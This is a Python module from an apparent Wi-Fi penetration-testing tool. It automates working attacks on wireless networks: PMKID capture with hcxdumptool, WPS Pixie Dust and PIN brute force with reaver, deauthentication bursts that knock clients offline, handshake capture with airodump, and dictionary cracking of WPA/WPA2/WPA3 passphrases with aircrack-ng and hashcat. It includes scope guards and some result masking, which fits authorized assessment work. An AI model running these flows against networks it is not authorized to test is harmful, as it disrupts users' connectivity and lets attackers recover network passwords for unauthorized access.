"""Attack flow helpers extracted from the main controller."""

from __future__ import annotations

from datetime import datetime
from collections import deque
import os
from pathlib import Path
import queue
import re
import shutil
import subprocess
import threading
import time

from rich import box
from rich.live import Live
from rich.prompt import Prompt
from rich.markup import escape as escape_markup
from rich.table import Table

from adapters.system_tools import terminate_process
from app.ui import BORDER_STYLE
from app.ui.components import literal
from app.safety import sanitize_filename
from app.services.attacks.capture_guard import CaptureGuard, report_interruption, report_scope_expired
from app.services.attacks.handshake_engine import (
    PMKID_SUFFIXES,
    discover_capture_files,
    pmkid_file_contains_bssid,
    spawn_process,
)
from app.services.runtime_helpers import (
    ensure_networks_lock,
    network_is_wpa3,
    require_selected_network,
    selected_network_record,
    skip_psk_for_target,
)
from attacks.commands import (
    aircrack_check,
    aircrack_crack,
    airodump_capture,
    aireplay_deauth,
    hashcat_crack,
    hashcat_mode_for_hash_file,
    hcxdumptool_capture,
    hcxpcapngtool_convert,
)
from attacks.parsers import (
    extract_hashcat_password_for_bssid,
    extract_wifi_password,
    has_aircrack_handshake,
    is_valid_wifi_password,
    parse_aircrack_network_info,
)
from wifi.playbook import recommend_assessment
from config import DEFAULT_WORDLIST, HANDSHAKE_DIR, ROCKYOU_WORDLIST


HYBRID_DEAUTH_MAX_TARGETS = 5
HYBRID_DEAUTH_TIMEOUT_SECONDS = 10
HYBRID_PMKID_PHASE_SECONDS = 20
HYBRID_CRACK_TIMEOUT_SECONDS = 180
MAX_CRACK_OUTPUT_CHARS = 100_000
MAX_DICTIONARY_OUTPUT_LINES = 400


def _convert_pmkid_capture(pcapng_file: Path, hash_file: Path) -> bool:
    """Convert a live pcapng and report whether a non-empty hash file exists."""
    if not pcapng_file.exists() or pcapng_file.stat().st_size <= 0:
        return False
    try:
        subprocess.run(
            hcxpcapngtool_convert(hash_file, pcapng_file),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=60,
        )
    except (subprocess.TimeoutExpired, OSError):
        return False
    return hash_file.exists() and hash_file.stat().st_size > 0


def convert_pcapng_to_hash(app, pcapng_file: Path, hash_file: Path) -> bool:
    """Convert a capture for cracking, reporting a missing hcxtools install.

    ``hcxpcapngtool`` is an optional dependency, so selecting a ``.pcapng``
    without it previously raised ``FileNotFoundError`` out of the dictionary
    flow and aborted the whole TUI.
    """
    try:
        subprocess.run(
            hcxpcapngtool_convert(hash_file, pcapng_file),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            timeout=60,
            check=False,
        )
    except FileNotFoundError:
        app.console.print(
            "[bold red]hcxpcapngtool is not installed; install hcxtools to convert "
            "PCAPNG captures.[/]"
        )
        app.logger.error("hcxpcapngtool missing while converting %s", pcapng_file)
        return False
    except (subprocess.TimeoutExpired, OSError) as exc:
        app.console.print(f"[bold red]Conversion failed: {exc}[/]")
        app.logger.error("PCAPNG conversion failed for %s: %s", pcapng_file, exc)
        return False
    if not hash_file.exists() or hash_file.stat().st_size == 0:
        app.console.print("[bold red]Failed to convert PMKID file to hashcat format![/]")
        return False
    return True


def run_pmkid_attack(app) -> None:
    """Run PMKID capture flow."""
    record = require_selected_network(app)
    if not record:
        return
    bssid, network = record
    if skip_psk_for_target(app, network, action="PMKID capture"):
        return

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    handshake_dir = HANDSHAKE_DIR
    handshake_dir.mkdir(parents=True, exist_ok=True)

    safe_ssid = sanitize_filename(network.get("ssid"), fallback="network")
    output_file = handshake_dir / f"pmkid_{safe_ssid}_{timestamp}"
    output_pcapng = output_file.with_suffix(".pcapng")
    output_hash = output_file.with_suffix(".22000")
    pmkid_found = False
    start_time = time.time()
    last_convert = 0.0
    convert_interval = 3.0
    process = None

    def create_status_table():
        current_time = time.time()
        elapsed = int(current_time - start_time)
        hours = elapsed // 3600
        minutes = (elapsed % 3600) // 60
        seconds = elapsed % 60
        elapsed_str = f"{hours:02d}:{minutes:02d}:{seconds:02d}"

        table = Table(show_header=True, header_style="bold magenta", box=box.MINIMAL, border_style=BORDER_STYLE)
        table.add_column("BSSID", style="cyan")
        table.add_column("Channel", style="green")
        table.add_column("ESSID", style="yellow")
        table.add_column("Clients", style="cyan")
        table.add_column("Status", style="green")
        table.add_column("Time Elapsed", style="yellow")

        status = "[bold green]PMKID Found! (Continuing...)" if pmkid_found else "[info]Capturing..."
        table.add_row(
            literal(bssid),
            str(network["channel"]),
            literal(network["ssid"]),
            str(len(network["clients"])),
            status,
            elapsed_str,
        )
        return table

    guard = CaptureGuard(app, scope=getattr(app.logger, "scope", None))
    guard.start()
    try:
        process = spawn_process(
            app,
            hcxdumptool_capture(app.interface_name, output_pcapng, network["channel"]),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        if process is None:
            app.console.print("\n[warning]PMKID capture could not start.[/]")
            return
        with Live(refresh_per_second=4) as live:
            while True:
                live.update(create_status_table())
                if guard.lost():
                    report_interruption(app, guard)
                    break
                if guard.expired():
                    report_scope_expired(app, guard)
                    break
                if process.poll() is not None:
                    app.console.print("\n[warning]hcxdumptool exited unexpectedly.[/]")
                    break
                now = time.time()
                if now - last_convert >= convert_interval:
                    last_convert = now
                    if _convert_pmkid_capture(output_pcapng, output_hash):
                        if not pmkid_found and pmkid_file_contains_bssid(output_hash, bssid):
                            pmkid_found = True
                            app.logger.info(
                                f"PMKID for target {bssid} captured successfully (continuing). Saved to: {output_hash}",
                            )
                time.sleep(0.25)

    except KeyboardInterrupt:
        app.console.print("\n[bold yellow]PMKID attack stopped by user.[/]")
    finally:
        guard.stop()
        terminate_process(process)

        if not pmkid_found and _convert_pmkid_capture(output_pcapng, output_hash):
            pmkid_found = pmkid_file_contains_bssid(output_hash, bssid)

        if pmkid_found:
            app.console.print(f"\n[bold green]PMKID attack completed successfully. File saved to: {output_hash}[/]")
        else:
            app.console.print("\n[bold yellow]PMKID attack completed without capturing PMKID.[/]")

        app.logger.info(f"PMKID attack completed: {'Successful' if pmkid_found else 'Failed'}")
        guard.record(
            "pmkid_capture",
            bssid,
            "verified" if pmkid_found else "failed",
            f"hash {output_hash}",
        )
        app.current_menu = "attack"


def run_wps_attack(app) -> None:
    """Run WPS Pixie Dust or PIN brute-force flow."""
    record = require_selected_network(app)
    if not record:
        return
    bssid, network = record
    if not network.get("wps"):
        app.console.print("[bold red]Selected network does not have WPS enabled![/]")
        return

    app.console.print("\n[bold yellow]WPS Attack:[/]")
    app.console.print("1. Pixie Dust attack")
    app.console.print("2. PIN brute force")
    app.console.print("0. Back")

    choice = Prompt.ask("Select an option")
    if choice == "0":
        return
    if choice not in {"1", "2"}:
        app.console.print("[bold red]Invalid choice.[/]")
        return

    process = None
    try:
        app.command_runner.set_wireless_channel(app.interface_name, network["channel"])
        cmd = [
            "reaver",
            "-i",
            str(app.interface_name),
            "-b",
            bssid,
            "-c",
            str(network["channel"]),
            "-vv",
        ]
        if choice == "1":
            app.console.print("[bold blue]Starting Pixie Dust attack...[/]")
            cmd.extend(["-K", "1"])
        else:
            app.console.print("[bold blue]Starting PIN brute force...[/]")

        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )

        with Live(refresh_per_second=4) as live:
            while True:
                output = process.stdout.readline()
                if output == "" and process.poll() is not None:
                    break
                if output:
                    table = Table(show_header=True, header_style="bold magenta", box=box.MINIMAL, border_style=BORDER_STYLE)
                    table.add_column("Network", style="cyan")
                    table.add_column("Status", style="yellow")
                    if "WPS PIN:" in output or "WPA PSK:" in output:
                        app.console.print("[warning]Sensitive result masked.[/]")
                        break
                    table.add_row(literal(network["ssid"]), "Running")
                    live.update(table)

    except FileNotFoundError:
        app.console.print("[bold red]reaver is not installed. Install it with: sudo apt install reaver[/]")
    except KeyboardInterrupt:
        app.console.print("\n[bold yellow]WPS attack stopped by user.[/]")
    finally:
        terminate_process(process)
        app.current_menu = "attack"


def select_deauth_targets(clients, limit: int = HYBRID_DEAUTH_MAX_TARGETS) -> list[str]:
    """Return a deterministic, bounded client list for a deauth burst."""
    if not clients:
        return []
    return sorted(str(client) for client in clients)[: max(0, int(limit))]


def run_deauth_burst(app, bssid: str, clients, *, count: int = 2) -> int:
    """Send one bounded deauth burst; returns the number of commands attempted."""
    commands = [aireplay_deauth(app.interface_name, bssid=bssid, count=count)]
    commands.extend(
        aireplay_deauth(app.interface_name, bssid=bssid, count=count, client=client)
        for client in clients
    )
    attempted = 0
    for command in commands:
        try:
            subprocess.run(
                command,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=HYBRID_DEAUTH_TIMEOUT_SECONDS,
            )
            attempted += 1
        except (subprocess.TimeoutExpired, OSError):
            continue
    return attempted


def capture_references_target(cap_file: Path, bssid: str) -> bool:
    """Check that a capture mentions the target AP; keep it when uncertain."""
    try:
        result = subprocess.run(aircrack_check(cap_file), capture_output=True, text=True, timeout=30)
    except (subprocess.TimeoutExpired, OSError):
        # Never delete a capture that could still belong to the target.
        return True
    return bssid.lower() in (result.stdout or "").lower()


def cleanup_hybrid_captures(handshake_dir: Path, prefix: str, bssid: str, keep: Path | None = None) -> None:
    """Remove auxiliary files and captures that do not belong to the target."""
    for ext in (".csv", ".netxml"):
        for path in handshake_dir.glob(f"{prefix}*{ext}"):
            try:
                path.unlink()
            except OSError:
                pass
    for path in handshake_dir.glob(f"{prefix}*.cap"):
        if keep is not None and path == keep:
            continue
        if capture_references_target(path, bssid):
            continue
        try:
            path.unlink()
        except OSError:
            pass


def run_hybrid_pmkid_phase(app, pcapng_file: Path, channel: int, duration: float = HYBRID_PMKID_PHASE_SECONDS) -> None:
    """Run hcxdumptool only after airodump-ng has released the interface."""
    proc = None
    try:
        proc = spawn_process(
            app,
            hcxdumptool_capture(app.interface_name, pcapng_file, channel),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        if proc is None:
            return
        try:
            proc.wait(timeout=max(0.0, duration))
        except subprocess.TimeoutExpired:
            pass
    except OSError as exc:
        app.logger.error(f"Hybrid PMKID phase failed: {exc}")
    finally:
        terminate_process(proc)


def _pump_tool_output(process, output_queue: "queue.Queue[str]", finished) -> None:
    """Drain a tool's stdout into a bounded queue so the UI thread never blocks."""
    stream = getattr(process, "stdout", None)
    if stream is None:
        finished.set()
        return
    try:
        for line in iter(stream.readline, ""):
            while True:
                try:
                    output_queue.put_nowait(line)
                    break
                except queue.Full:
                    try:
                        output_queue.get_nowait()
                    except queue.Empty:
                        pass
    except (OSError, ValueError):
        return
    finally:
        try:
            stream.close()
        except (OSError, ValueError):
            pass
        finished.set()


def _bounded_output(text: str | None) -> str:
    value = text or ""
    return value[-MAX_CRACK_OUTPUT_CHARS:]


def crack_hybrid_capture(
    app,
    handshake_file: Path | None,
    pmkid_hash: Path | None,
    wordlist=None,
    bssid: str = "",
) -> str:
    """Crack a hybrid capture with the existing dictionary tools (bounded, optional)."""
    wordlist_path = Path(wordlist) if wordlist else Path(DEFAULT_WORDLIST)
    if not wordlist_path.exists():
        app.console.print(f"[warning]Hybrid crack skipped: wordlist not found ({wordlist_path}).[/]")
        return ""
    if pmkid_hash and Path(pmkid_hash).is_file():
        try:
            result = subprocess.run(
                hashcat_crack(
                    pmkid_hash,
                    wordlist_path,
                    mode=hashcat_mode_for_hash_file(pmkid_hash),
                    workload=3,
                    force=True,
                ),
                capture_output=True,
                text=True,
                timeout=HYBRID_CRACK_TIMEOUT_SECONDS,
            )
        except (subprocess.TimeoutExpired, OSError) as exc:
            app.logger.error(f"Hybrid hashcat crack failed: {exc}")
            result = None
        if result is not None:
            output = _bounded_output(result.stdout)
            password = (
                extract_hashcat_password_for_bssid(output, bssid)
                if bssid
                else extract_wifi_password(output, include_hashcat=True)
            )
            if password:
                return password
    if handshake_file and Path(handshake_file).is_file():
        try:
            result = subprocess.run(
                aircrack_crack(handshake_file, wordlist_path, None),
                capture_output=True,
                text=True,
                timeout=HYBRID_CRACK_TIMEOUT_SECONDS,
            )
        except (subprocess.TimeoutExpired, OSError) as exc:
            app.logger.error(f"Hybrid aircrack crack failed: {exc}")
            return ""
        return extract_wifi_password(_bounded_output(result.stdout), include_hashcat=False) or ""
    return ""


def run_hybrid_attack(app) -> None:
    """Run hybrid attack flow using both handshake and PMKID capture."""
    record = require_selected_network(app)
    if not record:
        return
    bssid, network = record
    if skip_psk_for_target(app, network, action="hybrid handshake/PMKID capture"):
        return
    playbook = recommend_assessment(network)

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_ssid = sanitize_filename(network.get("ssid"), fallback="network")

    handshake_dir = HANDSHAKE_DIR
    handshake_dir.mkdir(exist_ok=True)

    handshake_file = handshake_dir / f"handshake_{safe_ssid}_{timestamp}"
    pmkid_file = handshake_dir / f"pmkid_{safe_ssid}_{timestamp}"
    pmkid_pcapng = pmkid_file.with_suffix(".pcapng")
    pmkid_hash = pmkid_file.with_suffix(".22000")

    handshake_found = False
    pmkid_found = False
    cancelled = False
    dump_proc = None
    start_time = time.time()
    last_convert = 0.0
    convert_interval = 3.0
    final_handshake = None

    known_clients = set(network["clients"])
    last_client_check = time.time()
    client_check_interval = 5
    client_lock = threading.Lock()
    networks_lock = ensure_networks_lock(app)

    is_wpa3 = network_is_wpa3(network)
    security_type = "WPA3" if is_wpa3 else "WPA/WPA2"

    def create_status_table():
        current_time = time.time()
        elapsed = int(current_time - start_time)
        hours = elapsed // 3600
        minutes = (elapsed % 3600) // 60
        seconds = elapsed % 60
        elapsed_str = f"{hours:02d}:{minutes:02d}:{seconds:02d}"

        table = Table(show_header=True, header_style="bold magenta", box=box.MINIMAL, border_style=BORDER_STYLE)
        table.add_column("BSSID", style="cyan")
        table.add_column("Channel", style="green")
        table.add_column("ESSID", style="yellow")
        table.add_column("Clients", style="cyan")
        table.add_column("Status", style="green")
        table.add_column("Time Elapsed", style="yellow")

        with client_lock:
            status = "[success]Handshake found (continuing)." if handshake_found else "[info]Capturing..."
            table.add_row(
                bssid,
                str(network["channel"]),
                network["ssid"],
                str(len(known_clients)),
                status,
                elapsed_str,
            )
        return table

    def check_for_new_clients():
        nonlocal last_client_check
        current_time = time.time()
        if current_time - last_client_check < client_check_interval:
            return
        last_client_check = current_time
        with networks_lock:
            if bssid in app.networks:
                current_clients = set(app.networks[bssid]["clients"])
                with client_lock:
                    new_clients = current_clients - known_clients
                    if new_clients:
                        known_clients.update(new_clients)

    def check_for_handshake():
        nonlocal handshake_found, pmkid_found, final_handshake
        if not handshake_found:
            cap_files = list(handshake_dir.glob(f"handshake_{safe_ssid}_{timestamp}*.cap"))
            if cap_files:
                try:
                    result = subprocess.run(
                        aircrack_check(cap_files[0]), capture_output=True, text=True, timeout=30
                    )
                except (subprocess.TimeoutExpired, OSError):
                    result = None
                if result is not None and has_aircrack_handshake(result.stdout, bssid):
                    handshake_found = True
                    final_handshake = handshake_dir / f"handshake_{safe_ssid}_{timestamp}.cap"
                    shutil.move(str(cap_files[0]), str(final_handshake))
                    app.logger.info(
                        f"Hybrid: {security_type} handshake saved to {final_handshake} "
                        "(continuing until Ctrl+C)",
                    )

        if not pmkid_found and _convert_pmkid_capture(pmkid_pcapng, pmkid_hash):
            if pmkid_file_contains_bssid(pmkid_hash, bssid):
                pmkid_found = True
                app.logger.info(
                    f"Hybrid: PMKID saved to {pmkid_hash} (continuing until Ctrl+C)",
                )

    guard = CaptureGuard(app, scope=getattr(app.logger, "scope", None))
    guard.start()
    try:
        # Deauth runs once, before airodump-ng starts, and is bounded so a slow
        # aireplay call never stalls the live refresh loop.
        if not playbook.skip_deauth:
            deauth_targets = select_deauth_targets(network["clients"])
            if deauth_targets:
                run_deauth_burst(app, bssid, deauth_targets)
                app.logger.info(f"Hybrid: deauth burst sent to {len(deauth_targets)} client(s)")

        dump_proc = spawn_process(
            app,
            airodump_capture(
                app.interface_name,
                channel=network["channel"],
                bssid=bssid,
                output_prefix=handshake_file,
            ),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        if dump_proc is None:
            app.console.print("\n[warning]Hybrid capture could not start.[/]")
            return

        with Live(refresh_per_second=4) as live:
            while True:
                live.update(create_status_table())
                if dump_proc.poll() is not None:
                    app.console.print("\n[warning]airodump-ng exited unexpectedly.[/]")
                    break
                if guard.expired():
                    report_scope_expired(app, guard)
                    break
                if guard.lost():
                    report_interruption(app, guard)
                    break
                check_for_new_clients()
                now = time.time()
                if now - last_convert >= convert_interval:
                    last_convert = now
                    check_for_handshake()
                time.sleep(0.25)

    except KeyboardInterrupt:
        cancelled = True
        if handshake_found or pmkid_found:
            app.console.print("\n[bold green]Attack stopped by user. Captures were successful![/]")
        else:
            app.console.print("\n[bold yellow]Attack stopped by user. No captures were made.[/]")
    finally:
        guard.stop()
        terminate_process(dump_proc)

        # The radio is free again; the PMKID phase runs strictly after airodump
        # and is skipped on user abort so Ctrl+C stays responsive.
        if not pmkid_found and not cancelled and not guard.expired():
            run_hybrid_pmkid_phase(app, pmkid_pcapng, network["channel"])
            check_for_handshake()

        cleanup_hybrid_captures(
            handshake_dir,
            f"handshake_{safe_ssid}_{timestamp}",
            bssid,
            keep=final_handshake,
        )

        results_table = Table(
            show_header=True,
            header_style="bold magenta",
            box=box.MINIMAL,
            border_style=BORDER_STYLE,
            title="[bold blue]Attack Results[/]",
        )
        results_table.add_column("Method", style="cyan")
        results_table.add_column("Status", style="yellow")
        results_table.add_column("File", style="green")

        if handshake_found:
            results_table.add_row("Handshake", "[success]Captured.[/]", literal(final_handshake))
        else:
            results_table.add_row("Handshake", "[error]Failed.[/]", "")

        if pmkid_found:
            results_table.add_row("PMKID", "[success]Captured.[/]", str(pmkid_hash))
        else:
            results_table.add_row("PMKID", "[error]Failed.[/]", "")

        app.console.print("\n", results_table)

        if handshake_found or pmkid_found:
            app.console.print("\n[success]Hybrid attack completed successfully.[/]")
            app.console.print("[yellow]Attempting dictionary crack on captured artifacts...[/]")
            recovered = crack_hybrid_capture(
                app,
                final_handshake,
                pmkid_hash if pmkid_found else None,
                bssid=bssid,
            )
            if recovered:
                app.console.print(f"\n[success]Passphrase recovered:[/] [warning]{escape_markup(recovered)}[/]")
            else:
                app.console.print("[yellow]No passphrase recovered. Use Dictionary Attack with a larger wordlist.[/]")
        else:
            app.console.print("\n[error]Hybrid attack failed. No hashes captured.[/]")

        app.logger.info(f"Hybrid attack completed - Handshake: {handshake_found}, PMKID: {pmkid_found}")
        recorder = getattr(app.logger, "record_result", None)
        if callable(recorder):
            recorder(
                "hybrid_capture",
                bssid,
                "captured" if (handshake_found or pmkid_found) else "failed",
                f"handshake={handshake_found} pmkid={pmkid_found}",
            )
        app.current_menu = "attack"


def run_capture_handshake(app) -> None:
    """Capture WPA/WPA2/WPA3 handshake with the advanced capture engine."""
    from app.services.attacks.handshake_engine import run_handshake_capture_engine

    run_handshake_capture_engine(app)


def run_dictionary_attack(app) -> None:
    """Run dictionary attack for handshake or PMKID files."""
    HANDSHAKE_DIR.mkdir(parents=True, exist_ok=True)
    record = selected_network_record(app)
    network = record[1] if record else None
    is_wpa3 = network_is_wpa3(network)

    app.console.print("\n[bold yellow]Dictionary Attack:[/]")
    app.console.print("1. Use handshake file")
    app.console.print("2. Use PMKID file")
    if is_wpa3:
        app.console.print("3. Use WPA3 SAE hash")
    app.console.print("0. Back")

    choice = Prompt.ask("Select an option")
    if choice == "0":
        return
    selected_file = None
    if choice == "1":
        handshake_files = discover_capture_files(HANDSHAKE_DIR, suffixes=(".cap",))
        if not handshake_files:
            app.console.print("[bold red]No handshake files found in 'handshake' directory![/]")
            return

        app.console.print("\n[bold green]Available Handshake Files:[/]")
        for idx, file in enumerate(handshake_files, 1):
            result = subprocess.run(aircrack_check(file), capture_output=True, text=True, timeout=30)
            status = "[green]Valid" if has_aircrack_handshake(result.stdout) else "[red]Invalid"
            app.console.print(f"{idx}. {file.name} - {status}")

        file_choice = Prompt.ask(
            "\nSelect handshake file (0 to cancel)",
            choices=["0"] + [str(i) for i in range(1, len(handshake_files) + 1)],
        )
        if file_choice == "0":
            return

        selected_file = handshake_files[int(file_choice) - 1]
        result = subprocess.run(aircrack_check(selected_file), capture_output=True, text=True, timeout=30)
        if not has_aircrack_handshake(result.stdout):
            app.console.print("[bold red]Selected file does not contain a valid handshake![/]")
            return
    elif choice == "2" or (choice == "3" and is_wpa3):
        label = "WPA3 SAE hash" if choice == "3" else "PMKID"
        app.console.print(f"\n[bold yellow]{label} File Options:[/]")
        app.console.print(f"1. Select from captured {label} files")
        app.console.print(f"2. Specify custom {label} file path")
        app.console.print("0. Cancel")

        pmkid_option = Prompt.ask("Choose file option", choices=["0", "1", "2"])
        if pmkid_option == "0":
            return
        if pmkid_option == "1":
            pmkid_files = discover_capture_files(HANDSHAKE_DIR, suffixes=PMKID_SUFFIXES)
            pmkid_files = [
                path
                for path in pmkid_files
                if path.suffix.lower() != ".pcapng" or path.name.startswith("pmkid_")
            ]
            if not pmkid_files:
                app.console.print(f"[bold red]No {label} files found in 'handshake' directory![/]")
                return
            app.console.print(f"\n[bold green]Available {label} Files:[/]")
            for idx, file in enumerate(pmkid_files, 1):
                app.console.print(f"{idx}. {file.name}")
            file_choice = Prompt.ask(
                "\nSelect file (0 to cancel)",
                choices=["0"] + [str(i) for i in range(1, len(pmkid_files) + 1)],
            )
            if file_choice == "0":
                return
            selected_file = pmkid_files[int(file_choice) - 1]
            if selected_file.suffix.lower() == ".pcapng":
                output_file = selected_file.with_suffix(".22000")
                app.console.print("[bold blue]Converting PCAPNG to hashcat format...[/]")
                if not convert_pcapng_to_hash(app, selected_file, output_file):
                    return
                selected_file = output_file
        else:
            file_path = Prompt.ask("Enter path to hash file (absolute or relative path)")
            selected_file = Path(file_path)
            if not selected_file.exists():
                app.console.print(f"[bold red]File not found: {selected_file}[/]")
                return
            if selected_file.suffix.lower() == ".pcapng":
                output_file = selected_file.with_suffix(".22000")
                app.console.print("[bold blue]Converting PCAPNG to hashcat format...[/]")
                if not convert_pcapng_to_hash(app, selected_file, output_file):
                    return
                selected_file = output_file
    else:
        app.console.print("[bold red]Invalid choice.[/]")
        return

    if selected_file is None:
        app.console.print("[bold red]No hash file selected.[/]")
        return

    app.console.print("\n[bold yellow]Select Wordlist:[/]")
    app.console.print(f"1. Use default wordlist ({DEFAULT_WORDLIST})")
    app.console.print(f"2. Use rockyou wordlist ({ROCKYOU_WORDLIST})")
    app.console.print("3. Specify custom wordlist path")
    app.console.print("0. Cancel")
    wordlist_choice = Prompt.ask("Choose wordlist option (0 to cancel)", choices=["0", "1", "2", "3"])

    if wordlist_choice == "0":
        return

    if wordlist_choice == "1":
        wordlist = str(DEFAULT_WORDLIST)
        if not os.path.exists(wordlist):
            app.console.print(f"[bold red]Default wordlist not found: {wordlist}[/]")
            return
    elif wordlist_choice == "2":
        wordlist = str(ROCKYOU_WORDLIST)
        if not os.path.exists(wordlist):
            app.console.print(f"[bold red]Rockyou wordlist not found: {wordlist}[/]")
            return
    else:
        wordlist = Prompt.ask("Enter path to wordlist")
        if not os.path.exists(wordlist):
            app.console.print(f"[bold red]Wordlist not found: {wordlist}[/]")
            return

    app.console.print(f"\n[bold green]Starting dictionary attack against: {selected_file.name}[/]")
    app.console.print(f"[bold blue]Using wordlist: {wordlist}[/]")
    app.console.print("[bold yellow]This process may take some time. Press Ctrl+C to stop.[/]")
    start_time = time.time()
    password_found = False
    last_progress = 0
    last_speed = "0 k/s"
    last_tested_keys = 0
    current_key = ""
    process = None

    def create_status_display():
        progress_percent = last_progress / 100
        filled_length = int(50 * progress_percent)
        empty_length = 50 - filled_length
        if progress_percent < 0.3:
            color = "bright_red"
        elif progress_percent < 0.6:
            color = "bright_yellow"
        elif progress_percent < 0.9:
            color = "bright_green"
        else:
            color = "bright_blue"
        return f"[{color}]{'=' * filled_length}[/][dim]{'-' * empty_length}[/] [bold {color}]{last_progress:.2f}%[/]"

    bssid = None
    essid = None
    is_wpa3 = False
    try:
        aircrack_result = subprocess.run(aircrack_check(selected_file), capture_output=True, text=True, timeout=30)
        network_info = parse_aircrack_network_info(aircrack_result.stdout)
        if network_info:
            bssid = network_info.bssid
            essid = network_info.essid
            is_wpa3 = network_info.is_wpa3
            if is_wpa3:
                app.console.print("[bold blue]WPA3 network detected[/]")
            app.logger.info(f"Extracted from handshake - BSSID: {bssid}, ESSID: {essid}, WPA3: {is_wpa3}")
    except Exception as exc:
        app.logger.error(f"Error extracting network info: {str(exc)}")

    uses_hashcat = False
    if choice in {"2", "3"}:
        uses_hashcat = True
        hash_mode = hashcat_mode_for_hash_file(selected_file)
        cmd = hashcat_crack(selected_file, wordlist, mode=hash_mode, workload=3, force=True)
        app.console.print(f"[bold blue]Using hashcat for hash cracking (mode {hash_mode})[/]")
    else:
        # Avoid forcing ESSID: malformed/ambiguous ESSID parsing can block valid cracks.
        cmd = aircrack_crack(selected_file, wordlist, None)
        app.console.print("[bold blue]Using aircrack-ng for dictionary attack[/]")

    try:
        process = subprocess.Popen(
            cmd,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        all_output = deque(maxlen=MAX_DICTIONARY_OUTPUT_LINES)
        output_queue: queue.Queue[str] = queue.Queue(maxsize=MAX_DICTIONARY_OUTPUT_LINES)
        output_closed = threading.Event()
        reader = threading.Thread(
            target=_pump_tool_output,
            args=(process, output_queue, output_closed),
            daemon=True,
        )
        reader.start()
        with Live(create_status_display(), refresh_per_second=4) as live:
            while True:
                # Poll with a timeout so a silent tool cannot freeze the UI;
                # Ctrl+C stays responsive while the attack runs.
                try:
                    line = output_queue.get(timeout=0.25)
                except queue.Empty:
                    if output_closed.is_set() or process.poll() is not None:
                        break
                    live.update(create_status_display())
                    continue
                line = line.strip()
                if line:
                    all_output.append(line)
                    app.logger.debug(f"Aircrack output: {line}")
                try:
                    progress_match = re.search(r"(\d+\.\d+)%", line)
                    if progress_match:
                        last_progress = float(progress_match.group(1))
                    if is_wpa3 and "Progress.....: " in line:
                        progress_parts = line.split("Progress.....: ")[1].split("%")[0].strip()
                        try:
                            last_progress = float(progress_parts)
                        except Exception:
                            pass
                    keys_match = re.search(r"(\d+)/(\d+) keys tested", line)
                    if keys_match:
                        last_tested_keys = int(keys_match.group(1))
                    if is_wpa3 and "Speed.#1" in line:
                        speed_parts = line.split("Speed.#1.....: ")[1].strip()
                        last_speed = speed_parts
                    else:
                        speed_match = re.search(r"(\d+[\.,]\d+ [kMG]?/s)", line)
                        if speed_match:
                            last_speed = speed_match.group(1)

                    found_in_line = False
                    password_candidate = extract_wifi_password(line, include_hashcat=uses_hashcat)
                    if password_candidate:
                        current_key = password_candidate
                        password_found = True
                        app.logger.info(
                            f"Passphrase recovered for {network['ssid'] if network else selected_file.name}"
                        )
                        process.terminate()
                        found_in_line = True
                    if found_in_line:
                        break
                    if len(line) > 0:
                        live.update(create_status_display())
                    if any(x in line.lower() for x in ["reading", "loaded"]) and last_progress < 0.1:
                        last_progress = 0.05
                except Exception as exc:
                    app.logger.error(f"Error parsing aircrack output: {str(exc)}")

        # Stop the child with a bounded wait/kill, then fold the remaining
        # bounded queue into the analysis buffer (no unbounded pipe read).
        terminate_process(process)
        drained = 0
        while drained < MAX_DICTIONARY_OUTPUT_LINES:
            try:
                pending = output_queue.get_nowait()
            except queue.Empty:
                break
            if pending.strip():
                all_output.append(pending.strip())
            drained += 1
        last_progress = 100.0

        if not password_found:
            full_output = "\n".join(all_output)
            password_candidate = extract_wifi_password(full_output, include_hashcat=uses_hashcat)
            if password_candidate:
                current_key = password_candidate
                password_found = True
                app.logger.info("Passphrase recovered from tool output analysis")

        if password_found and not is_valid_wifi_password(current_key):
            app.logger.warning("Invalid password candidate detected - marking as not found")
            password_found = False
            current_key = ""

        elapsed_time = time.time() - start_time
        hours = int(elapsed_time // 3600)
        minutes = int((elapsed_time % 3600) // 60)
        seconds = int(elapsed_time % 60)
        elapsed_str = f"{hours:02d}:{minutes:02d}:{seconds:02d}"

        result_table = Table(
            show_header=True,
            header_style="bold magenta",
            box=box.MINIMAL,
            border_style=BORDER_STYLE,
            title="[bold blue]Dictionary Attack Results[/]",
        )
        result_table.add_column("Target", style="cyan")
        result_table.add_column("Status", style="green")
        result_table.add_column("Tested Keys", style="yellow")
        result_table.add_column("Speed", style="magenta")
        result_table.add_column("Time", style="blue")
        result_table.add_column("Password", style="red")

        if password_found and current_key and len(current_key) >= 8 and len(current_key) <= 63:
            status = "[success]CRACKED[/]"
            password_display = f"[warning]{escape_markup(current_key)}[/]"
        else:
            status = "[error]FAILED[/]"
            password_display = "[dim]Not Found[/dim]"
            password_found = False
            current_key = ""

        result_table.add_row(
            str(selected_file.name),
            status,
            str(last_tested_keys),
            last_speed,
            elapsed_str,
            password_display,
        )
        app.console.print("\n")
        app.console.print(result_table)
        if not password_found:
            app.logger.warning(f"Failed to crack password for {selected_file}")
    except KeyboardInterrupt:
        app.console.print("\n[bold yellow]Dictionary attack interrupted by user[/]")
        app.logger.info("Dictionary attack interrupted by user")
    except Exception as exc:
        app.console.print(f"\n[bold red]Error during dictionary attack: {str(exc)}[/]")
        app.logger.error(f"Error during dictionary attack: {str(exc)}")
    finally:
        terminate_process(process)
